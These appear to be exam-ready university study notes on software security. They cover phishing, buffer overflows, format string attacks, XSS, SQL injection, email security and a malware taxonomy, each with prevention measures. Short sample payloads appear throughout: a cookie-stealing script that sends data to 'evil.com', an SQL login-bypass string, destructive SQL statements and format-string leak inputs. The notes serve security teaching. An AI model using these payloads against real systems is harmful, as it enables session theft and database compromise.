# Module IV — Detailed Syllabus Topics (Exam-Ready Notes)

---

## 1. Software Vulnerabilities Overview

### Definition
A **Software Vulnerability** is a weakness, flaw, or bug in the design, implementation, or configuration of a software program that an attacker can exploit to execute unauthorized commands, access confidential data, or crash the system.

### Root Causes of Software Vulnerabilities (Asked in 2023 Q.8b)
1. **Lack of Input Validation / Sanitization:** Trusting user-supplied input directly without filtering leads to **SQL Injection**, **Cross-Site Scripting (XSS)**, and **Format String Attacks**.
2. **Unsafe Memory Management:** Using languages like C/C++ without bounds checking (`gets()`, `strcpy()`, `sprintf()`) causes **Buffer Overflows**.
3. **Broken Authentication & Session Management:** Predictable session tokens or weak password storage.
4. **Improper Access Control / Privilege Escalation:** Running programs with unnecessary `root` / `Administrator` privileges.
5. **Security Misconfiguration & Unpatched Dependencies:** Leaving default credentials enabled or using outdated third-party libraries.

---

## 2. Phishing Attacks

### Definition & Why It Is Called "Phishing" (Asked in 2023 Q.8a & 2024 Q.4a)
* **Definition:** **Phishing** is a social-engineering cyberattack in which an attacker sends **disguised emails or messages** pretending to be a trusted institution (like a bank, university, or Google) to trick victims into visiting a **masqueraded (fake) website** and revealing sensitive information such as usernames, passwords, OTPs, or credit card numbers.
* **Why is it called "Phishing"?**
  The word **"Phishing"** is a homophone of **"Fishing"**:
  1. Just like a fisherman throws a **bait on a hook** into the water hoping a fish will bite, a cybercriminal throws out thousands of deceptive emails ("lures/baits") hoping an unsuspecting user will "bite" and hand over their password.
  2. The spelling with **"Ph"** instead of **"F"** comes from early 1970s/1990s hacker culture known as **"Phone Phreaking"** (hacking telecommunication systems).

### Diagram: How a Phishing Attack Works
```
+------------+   1. Sends Fake "Urgent Bank Alert" Email   +---------------+
|  Attacker  |-------------------------------------------->| Victim (User) |
| (Phisher)  |   (Contains link: www.sbi-login-verify.com) +---------------+
+------------+                                                     |
      ^                                                            | 2. Clicks link &
      | 3. Steals credentials &                                    |    enters Password/OTP
      |    logs into REAL Bank                                     v
      |                                               +-------------------------+
      +-----------------------------------------------| Fake Masqueraded Website|
                                                      | (Looks identical to SBI)|
                                                      +-------------------------+
```

### Types of Phishing Attacks (Asked in 2022 Q.7a)
1. **Deceptive (Bulk / Spray) Phishing:** Mass emails sent to millions of random users claiming their account will be suspended.
2. **Spear Phishing:** Highly targeted phishing aimed at a **specific individual or organization**, customized with the victim's real name, job title, and department.
3. **Whaling (CEO Fraud):** A spear-phishing attack targeting **high-profile executives ("big fish" / Whales)** like CEOs, CFOs, or Board Members.
4. **Clone Phishing:** Attacker takes a legitimate email previously received by the victim, clones it identically, and replaces the legitimate link/attachment with a malicious one.
5. **Vishing (Voice Phishing):** Phishing conducted over **phone calls** (e.g., scammers pretending to be bank KYC officers asking for an OTP).
6. **Smishing (SMS Phishing):** Phishing conducted via **SMS text messages** or WhatsApp links.
7. **Pharming:** Poisoning DNS cache or the victim's `hosts` file so that even when the user types the correct URL (`www.mybank.com`), they are silently redirected to the hacker's fake IP address.

### Warning Signs of a Phishing Attack
1. **Mismatched / Look-Alike Domain Names (Typosquatting):** e.g., `paypa1.com` or `amazon-security-support.xyz` instead of `amazon.com`.
2. **Sense of Extreme Urgency or Fear:** *"Your bank account will be blocked in 2 hours unless you click here!"*
3. **Generic Greetings:** *"Dear Valued Customer"* instead of your registered name.
4. **Requests for Sensitive Data:** Legitimate banks never ask for PINs, CVVs, or OTPs via email.
5. **Suspicious Attachments:** `.exe`, `.scr`, `.zip`, or macro-enabled `.docm` files.

### Phishing Prevention Techniques & Which One Is Most Effective (Asked in 2019 Q.7a)
1. **Multi-Factor Authentication (MFA / 2FA — Especially Hardware FIDO2/WebAuthn Keys):** Requires a second factor beyond the password.
2. **Email Authentication Protocols (SPF, DKIM, DMARC):** Prevents attackers from spoofing an organization's official email domain.
3. **AI-Powered Anti-Phishing Email Filters & Browser Blocklists (Google Safe Browsing):** Automatically blocks known phishing URLs.
4. **User Security Awareness Training & Simulated Phishing Drills:** Teaching employees to inspect URLs before clicking.

* **Which Prevention Technique Is Most Effective and Why?**
  **Phishing-Resistant Multi-Factor Authentication (FIDO2 / WebAuthn / Passkeys)** combined with **User Awareness Training** is the **most effective defense**.
  * **Why?** Even if a user is tricked by a clever phishing email and types their password into a fake website, **FIDO2/WebAuthn cryptographically binds authentication to the real domain name in the browser**. Because the fake phishing website has a different domain name, the hardware key/passkey refuses to sign the login challenge, making credential theft **100% useless** to the attacker!

---

## 3. Buffer Overflow Vulnerability

### Definition
A **Buffer Overflow** (or **Buffer Overrun**) is a software vulnerability that occurs when a program writes **more data into a fixed-length memory buffer (array) than it can hold**, causing the excess data to overflow and **overwrite adjacent memory locations** on the stack or heap.

### Diagram: Stack Layout & How Stack Buffer Overflow Works
```
         HIGH MEMORY ADDRESSES
      +-------------------------+
      | Function Parameters     |
      +-------------------------+
      | Return Address (EIP)    | <--- Attacker overwrites this to point to Shellcode!
      +-------------------------+
      | Saved Frame Ptr (EBP)   |
      +-------------------------+  ^
      |                         |  | Buffer grows UPWARD toward Return Address
      | char buffer[8]          |  | when strcpy(buffer, 64_bytes_of_input) runs!
      +-------------------------+  |
         LOW MEMORY ADDRESSES
```

### How It Works
1. A C/C++ program allocates an 8-byte character array `char buffer[8];` on the stack and calls an unsafe function like `gets(buffer)` or `strcpy(buffer, user_input)` that does not check input length.
2. The attacker supplies a crafted input string containing:
   * **NOP Sled (`0x90`) + Malicious Shellcode** (machine instructions to spawn a root shell `/bin/sh`).
   * **New Return Address** that overwrites the function's saved **Return Address (`EIP`/`RIP`)** on the stack.
3. When the function finishes and executes `RET`, instead of returning to `main()`, the CPU jumps to the attacker's shellcode and executes it with the program's privileges!

### Prevention of Buffer Overflow
1. **Use Safe Bounded Functions:** Replace `gets()`, `strcpy()`, `sprintf()` with `fgets()`, `strncpy()`, `snprintf()`, or use memory-safe languages (Java, Python, Rust).
2. **Stack Canaries (StackGuard):** Places a random secret "canary" word just before the Return Address; if the canary is modified before `RET`, the program aborts immediately.
3. **DEP / NX Bit (Data Execution Prevention / Non-Executable Stack):** Marks the stack and heap memory pages as **non-executable** so injected shellcode cannot run.
4. **ASLR (Address Space Layout Randomization):** Randomizes the memory locations of the stack, heap, and libraries on every execution so the attacker cannot guess the jump address.

---

## 4. Format String Attack & Role of the Stack

### Definition
A **Format String Attack** is a software vulnerability in C/C++ programs that occurs when **unsanitized user input is passed directly as the format string argument** to formatting functions like `printf()`, `fprintf()`, `sprintf()`, or `syslog()`.

* **Vulnerable Code:** `printf(user_input);`  *(DANGEROUS!)*
* **Secure Code:** `printf("%s", user_input);`  *(SAFE!)*

### Role of the Stack in Format String Attacks (Asked in 2024 Q.4b & 2022 Q.8b)
In C, when `printf(format_string, arg1, arg2, ...)` is called, its arguments are pushed onto the **Call Stack**.
* The `printf()` function reads the format string character by character. Whenever it encounters a **format specifier** (`%x`, `%d`, `%s`, `%n`), it assumes a corresponding argument was pushed onto the stack and **automatically moves its internal stack pointer up the stack** to read or write the next 4/8-byte value!
* If the programmer writes `printf(user_input)` **without passing any extra arguments**, and the attacker inputs `"%x %x %x %x"`, `printf()` blindly walks up the **Call Stack** and prints out whatever local variables, passwords, cryptographic keys, or return addresses are sitting on the stack!

### Diagram: Role of Stack in Format String Attack
```
        CALL STACK IN MEMORY
      +------------------------------+
      | Secret Password / Key        | <--- 3rd %x reads this!
      +------------------------------+
      | Local Variable b = 0x1234    | <--- 2nd %x reads this!
      +------------------------------+
      | Local Variable a = 0xABCD    | <--- 1st %x reads this!
      +------------------------------+
      | Pointer to user_input        | <--- printf(user_input) starts here
      | ("%x %x %x %n")              |      and walks UP the stack!
      +------------------------------+
```

### Various Attacks Possible via Format String Vulnerability (Asked in 2024 Q.4b)
1. **Viewing / Leaking Stack Memory (Information Disclosure using `%x` or `%p`):**
   * Attacker inputs `"%08x.%08x.%08x.%08x"`. The program dumps raw hexadecimal values directly from the stack (exposing passwords, keys, stack canaries, and ASLR addresses).
2. **Reading Arbitrary Memory Locations (using `%s`):**
   * `%s` treats the value on the stack as a **memory address pointer** and prints the string stored at that address, allowing the attacker to read any memory address in the process.
3. **Denial of Service / Program Crash (using repeated `%s%s%s%s%s%s`):**
   * When `%s` tries to dereference an invalid or unmapped memory address on the stack, the operating system raises a **Segmentation Fault (`SIGSEGV`)**, crashing the server immediately.
4. **Overwriting Arbitrary Memory / Code Execution (using `%n`):**
   * In C, the **`%n`** specifier does **not** print anything—instead, it **writes the number of bytes printed so far** into the memory address pointed to by the stack argument!
   * Using `%n`, an attacker can overwrite the **Return Address** on the stack or the **Global Offset Table (GOT)** to hijack execution and run arbitrary shellcode!

---

## 5. Cross-Site Scripting (XSS)

### Definition
**Cross-Site Scripting (XSS)** is a client-side web security vulnerability in which an attacker injects **malicious client-side scripts (usually JavaScript)** into web pages viewed by other innocent users. When the victim's browser loads the page, it executes the malicious script because it trusts the website.
*(Note: It is abbreviated **XSS** instead of CSS to avoid confusion with Cascading Style Sheets).*

### Diagram: How Cross-Site Scripting (XSS) Works
```
+----------+   1. Injects <script>steal(document.cookie)</script>   +-------------------+
| Attacker |------------------------------------------------------->| Vulnerable Server |
+----------+                                                        | (Comment / Search)|
     ^                                                              +-------------------+
     |                                                                        |
     | 3. Victim's browser executes script &                                  | 2. Serves page
     |    sends Victim's Session Cookie to Attacker!                          v    with script
     |                                                              +-------------------+
     +--------------------------------------------------------------| Victim's Browser  |
                                                                    +-------------------+
```

### Three Different Types of XSS (Asked in 2023 Q.7a & 2019 Q.8i)

#### 1. Stored XSS (Persistent XSS / Type-I)
* **How it works:** The attacker injects malicious JavaScript (e.g., `<script>fetch('http://evil.com?c='+document.cookie)</script>`) into a **database** via a blog comment, forum post, or user profile field.
* **Impact:** Every single user who later views that page automatically executes the malicious script in their browser. **Most dangerous type of XSS.**

#### 2. Reflected XSS (Non-Persistent XSS / Type-II)
* **How it works:** The malicious script is embedded inside a **crafted URL** or search query (e.g., `http://site.com/search?q=<script>alert(1)</script>`). When the victim clicks the link, the server reflects the unescaped input straight back in the HTTP response HTML.
* **Impact:** Requires tricking the victim into clicking a link (often combined with phishing).

#### 3. DOM-Based XSS (Type-0)
* **How it works:** The vulnerability exists entirely in **client-side JavaScript code** (never even reaches the server). Client-side JS reads data from an untrusted source (like `location.hash` or `document.URL`) and writes it unsafely into the **Document Object Model (DOM)** using `.innerHTML` or `eval()`.

### Prevention of XSS
1. **Context-Aware Output Encoding / Escaping:** Convert `<`, `>`, `&`, `"`, `'` into HTML entities (`&lt;`, `&gt;`, `&amp;`, `&quot;`).
2. **HttpOnly Flag on Cookies:** Setting `Set-Cookie: session=xyz; HttpOnly; Secure` prevents JavaScript (`document.cookie`) from reading session cookies.
3. **Content Security Policy (CSP):** An HTTP response header that restricts where scripts can be loaded from and blocks inline `<script>` execution.

---

## 6. SQL Injection (SQLi) Attack

### Definition
**SQL Injection (SQLi)** is a critical server-side web vulnerability in which an attacker inserts malicious **Structured Query Language (SQL) statements** into an input field (such as a login form or URL parameter) to manipulate the backend database.

### Real-Life Example of SQL Injection (Asked in 2023 Q.7b)
Suppose a website login page uses the following vulnerable PHP/Java SQL query:
```sql
SELECT * FROM users WHERE username = '$user_input' AND password = '$password_input';
```
If an attacker enters the following string into the **Username** box:
```sql
admin' OR '1'='1' --
```
The resulting SQL query executed by the database becomes:
```sql
SELECT * FROM users WHERE username = 'admin' OR '1'='1' --' AND password = '...';
```
* **What happens?**
  1. In SQL, `--` is the **comment operator**, which completely deletes the password check!
  2. Since `'1'='1'` is **always TRUE**, the query returns the `admin` row and **logs the attacker in as Administrator without knowing the password!**

### Tools Used for SQL Injection Attack (Asked in 2023 Q.7b)
1. **`sqlmap`:** The most famous open-source automated penetration testing tool that detects and exploits SQL injection flaws and takes over database servers.
2. **Burp Suite:** Web proxy tool used to intercept HTTP requests and inject SQL payloads manually or via Intruder.
3. **Havij / jSQL Injection / BBQSQL:** Automated GUI-based SQL injection tools.
4. **OWASP ZAP (Zed Attack Proxy):** Open-source web application security scanner.

### Trouble / Damage an Attacker Can Cause by SQL Injection (Asked in 2018 Q.7b & 2022 Q.7b)
1. **Authentication Bypass:** Logging into any user or admin account without a password.
2. **Confidentiality Breach (Data Exfiltration):** Dumping the entire database (`UNION SELECT username, password, credit_card FROM users`).
3. **Integrity Loss (Data Tampering / Deletion):** Modifying account balances (`UPDATE accounts SET balance=999999`) or deleting entire tables (`DROP TABLE users;`).
4. **Remote Code Execution (RCE) on the OS:** Using database features like `xp_cmdshell` (MS SQL) or `INTO OUTFILE` (MySQL) to run OS commands and take full control of the server.

### Prevention of SQL Injection
1. **Prepared Statements (Parameterized Queries):** Separates SQL code from user data so user input is strictly treated as a literal value, never executable SQL commands.
2. **Stored Procedures & ORM Frameworks** (Hibernate, Prisma, Entity Framework).
3. **Input Validation & Principle of Least Privilege** on the database account.

---

## 7. Email Security (Security Services, PGP & S/MIME)

### Five Core Security Services of Email (Asked in Syllabus & 2018 Q.8a)
Standard SMTP email sends messages in **plaintext**, offering zero security. Email security standards (**PGP [Pretty Good Privacy]** and **S/MIME [Secure/Multipurpose Internet Mail Extensions]**) provide five core services:

1. **Privacy (Confidentiality):** Ensures no eavesdropper can read the email body.
   * *How achieved:* Encrypting the email with a one-time symmetric session key $K_s$ (AES/3DES), and encrypting $K_s$ with the **Recipient's Public Key ($PU_B$)** (Digital Envelope).
2. **Authentication of the Source:** Proves the email genuinely came from the claimed sender.
   * *How achieved:* Computing a cryptographic hash $H(M)$ (SHA-256) of the email and encrypting it with the **Sender's Private Key ($PR_A$)** to create a **Digital Signature**.
3. **Message Integrity:** Guarantees the email content was not altered in transit.
   * *How achieved:* Receiver recomputes $H(M')$ and compares it with the decrypted hash $D(PU_A, \text{Signature})$.
4. **Non-Repudiation of Origin:** Prevents the sender from denying later that they sent the email.
   * *How achieved:* Since only the sender possesses $PR_A$, the Digital Signature is legally binding proof.
5. **Establishing Keys:**
   * **In S/MIME:** Uses hierarchical **X.509 v3 Digital Certificates** issued by trusted **Certification Authorities (CAs)**.
   * **In PGP:** Uses a decentralized **"Web of Trust"** where users sign each other's public keys, plus ephemeral session keys encrypted per email.

### Diagram: How S/MIME / PGP Achieves Authentication, Integrity & Privacy Simultaneously
```
SENDER A:
  Message (M) ---> [ Hash (SHA-256) ] ---> Encrypt with Sender's Private Key (PR_A)
       |                                                  |
       +------------------> [ Append Signature ] <--------+
                                     |
                                     v
                     [ Compress (ZIP) & Encrypt with Session Key (K_s) ]
                                     |
       Session Key (K_s) -> [ Encrypt with Receiver's Public Key (PU_B) ]
                                     |
                                     v
                        Transmit Secure S/MIME Email
```

---

## 8. Malware Taxonomy: Viruses, Worms, Ransomware, Trojans & Trap Doors

### 1. Malware (Malicious Software)
**Malware** is an umbrella term for any software intentionally designed to infiltrate, damage, disrupt, or gain unauthorized access to a computer system (includes Viruses, Worms, Trojans, Ransomware, Spyware, Rootkits, and Trap Doors).

### 2. Computer Virus
* **Definition:** A **Virus** is a piece of malicious code that **attaches itself to a legitimate host program or file** (like an `.exe` or Word macro) and requires **human action** (opening or running the infected file) to execute and spread.
* **Four Phases of a Virus Lifecycle:**
  1. **Dormant Phase:** The virus is idle, waiting for a trigger (not all viruses have this).
  2. **Propagation Phase:** The virus copies itself into other uninfected programs on the disk.
  3. **Triggering Phase:** Activated by a specific event (e.g., a date like Friday the 13th or a file open count).
  4. **Execution Phase:** The malicious payload is executed (deleting files, corrupting the disk).

### 3. Computer Worm & The Slammer Worm (Asked in 2024 Q.4c)
* **Definition:** A **Worm** is a standalone, **self-replicating** malware program that spreads automatically across **computer networks** by exploiting security vulnerabilities **without needing a host file or human interaction**.
* **Note on the Slammer Worm (SQL Slammer — January 2003):**
  * **What it was:** One of the fastest-spreading computer worms in history, targeting a **buffer overflow vulnerability in Microsoft SQL Server 2000** (`UDP Port 1434`).
  * **How it worked:** The entire worm was just **376 bytes** long—small enough to fit inside a **single UDP packet**! Once a server received that single UDP packet, the buffer overflow executed in RAM (it never even wrote a file to the hard disk) and immediately started firing random IP addresses with copies of that 376-byte UDP packet.
  * **Impact:** Infected **75,000 servers within 10 minutes** (doubling in size every **8.5 seconds**), crashing Bank of America ATMs, airline flights, and 911 emergency systems worldwide.

### Comparison Table: Computer Virus vs. Computer Worm

| Feature | Computer Virus | Computer Worm |
| :--- | :--- | :--- |
| **Host Program Required?** | **Yes**; attaches itself to a host `.exe` or document. | **No**; standalone independent program. |
| **Human Action Needed?** | **Yes**; user must run/open the infected file. | **No**; self-replicates automatically over networks. |
| **Method of Spreading** | USB drives, email attachments, shared executables. | Network ports & OS/service vulnerabilities (e.g., SMB, UDP). |
| **Propagation Speed** | Comparatively slower. | **Extremely fast** (exponential network spread). |
| **Primary Damage** | Corrupts or deletes local files and boot sectors. | Consumes network bandwidth (DoS) and infects servers. |
| **Examples** | Melissa, ILOVEYOU, CIH (Chernobyl). | **SQL Slammer**, Morris Worm, WannaCry, Stuxnet. |

### 4. Ransomware Attack (Asked in 2023 Q.9ii)
* **Definition:** **Ransomware** is a type of extortion malware that **encrypts all of the victim's files** (using strong RSA + AES encryption) and displays a ransom note demanding payment (usually in cryptocurrency like Bitcoin) in exchange for the decryption key.
* **Double Extortion:** Modern ransomware also steals confidential company data before encrypting it and threatens to leak it publicly.
* **Examples:** **WannaCry (2017)**, LockBit, Ryuk, Petya.
* **Prevention:** Offline **3-2-1 Backups**, timely OS patching, disabling SMBv1, Endpoint Detection & Response (EDR).

### 5. Trap Doors (Backdoors) (Asked in 2024 Q.4c)
* **Definition:** A **Trap Door** (also called a **Backdoor**) is a secret, undocumented entry point built into a software program or operating system that allows someone aware of the trap door to **bypass normal authentication and security controls** and gain direct privileged access.
* **How Trap Doors Originate:**
  1. **Developer Debugging:** Programmers sometimes insert a hardcoded password or bypass hook during software development for fast testing and forget to remove it before shipping to production.
  2. **Malicious Insertion:** Hackers or Trojans install a persistent backdoor (e.g., Netcat listener or Rootkit) after compromising a server so they can re-enter anytime even if the user changes their password.
* **Prevention:** Strict source-code reviews, static application security testing (SAST), and file integrity monitoring (FIM).